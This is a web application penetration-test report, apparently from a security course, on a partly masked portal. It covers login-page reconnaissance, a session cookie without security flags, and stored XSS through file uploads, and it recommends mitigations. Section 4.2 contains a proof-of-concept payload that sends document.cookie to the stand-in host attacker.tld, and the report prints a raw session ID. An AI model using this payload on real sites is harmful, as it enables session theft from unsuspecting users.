# Web Application Security Assessment

**Date:** Oct 2025  
**Module:** Web Application Security  
**Status:** Completed  
**Target:** `***************.scsa.ge`

---

## 1. Executive Summary

A focused, two-part penetration test was performed against the target portal: (1) surface reconnaissance of the authorization page and (2) post-authenticated file-upload abuse. The login page exposed implementation details (library versions, authentication script) and leaked a raw `PHPSESSID`. After login, a malicious text/PDF upload delivered a stored XSS payload that executed when another user opened the file. Session hardening and robust output encoding are required to eliminate these issues.

---

## 2. Scope & Method

* **Assessment Areas:** Authorization page exposure, session handling, file upload handling, stored XSS behavior.  
* **Tools:** Browser DevTools (F12), manual HTTP inspection, crafted XSS payloads in `.txt`/`.pdf`, cURL for quick checks (see scripts).  
* **Constraints:** File upload limited to `.txt` and `.pdf`, yet payload execution still occurred when a second user opened the file.
* **Evidence Handling:** No screenshots are included because the target is sensitive; only textual steps and payloads are documented. See `CODE_OF_CONDUCT.md` and `LICENSE` for responsible-use expectations.

---

## 3. Authorization Page Reconnaissance

**Objective:** Identify exposed assets and session behaviors on the login/authorization page.  
**Approach:** Loaded the page in DevTools, reviewed Network/Source tabs, and inspected response headers/cookies.

### 3.1 Findings
* Publicly exposed **jQuery 3.5.1** (version string visible in source).  
* Authorization script (`auth.js`) reachable without authentication.  
* Response set a `PHPSESSID` cookie (`f33377a86a4da56d4b2cbe8ecca744dc`) with default flags.

### 3.2 Risks
* Version disclosure invites targeted CVE hunting against jQuery 3.5.1 and the exposed auth script.  
* Session hijacking risk from an unprotected `PHPSESSID` (no `HttpOnly`, `Secure`, or `SameSite` flags).

### 3.3 Hardening Actions
* Remove library version leakage or pin it server-side; serve minimized, fingerprinted assets.  
* Lock cookies with `HttpOnly`, `Secure`, and `SameSite=Lax/Strict`; rotate session IDs after login.  
* Gate sensitive scripts behind authentication or bundle them to reduce direct enumeration.

---

## 4. Post-Authorization File Upload XSS

**Objective:** Determine whether user-supplied files can trigger script execution in other users' sessions.  
**Approach:** Logged in with a student account, uploaded a crafted text/PDF payload, and had another user open it.

### 4.1 Behavior
* Uploads accept `.txt` and `.pdf`, but stored content renders without proper output encoding.  
* When a second user opens the uploaded file, the payload executes immediately and beacons out.

### 4.2 Proof-of-Concept Payload
```html
<!-- Save as payload.txt or payload.pdf (with embedded HTML) -->
<img src=x onerror="fetch('https://attacker.tld/beacon', {method:'POST',body:document.cookie})">
```

### 4.3 Impact
* Stored XSS enables session theft, CSRF token exfiltration, and privilege escalation via the victim's browser.  
* Attack requires only a single malicious upload and a secondary user viewing the file.

### 4.4 Mitigations
* Apply strict output encoding when rendering user-supplied files; disallow HTML interpretation for text/PDF previews.  
* Enforce content validation (e.g., PDF magic bytes, text sanitization) and strip active content.  
* Set a Content Security Policy that blocks inline scripts and restricts outbound destinations.  
* Add audit logging and rate limits on upload endpoints.

---

## 5. Consolidated Recommendations

1) **Cookie & Session Security:** `HttpOnly`, `Secure`, `SameSite`, session rotation post-login, short TTLs.  
2) **Input/Output Handling:** Avoid `innerHTML`/`document.write`; encode untrusted content before display.  
3) **Resource Hygiene:** Hide version strings, bundle/minify front-end assets, and restrict direct script access.  
4) **Headers & CSP:** Set `X-Content-Type-Options: nosniff`, `X-Frame-Options`, `Referrer-Policy`, and a restrictive CSP.  
5) **Abuse Prevention:** Rate-limit login/upload actions; monitor and alert on anomalous uploads or script-like content.

---

## 6. Reproduction Assets

* `scripts/01_login_surface_recon.sh` — cURL and grep workflow to snapshot the auth page, capture cookies, and flag exposed library versions.  
* `scripts/02_file_upload_xss_probe.sh` — payload generator plus upload outline to reproduce the stored XSS (fill in the real upload endpoint and session cookie).  
* Original short-form notes remain in `report.md` for reference.
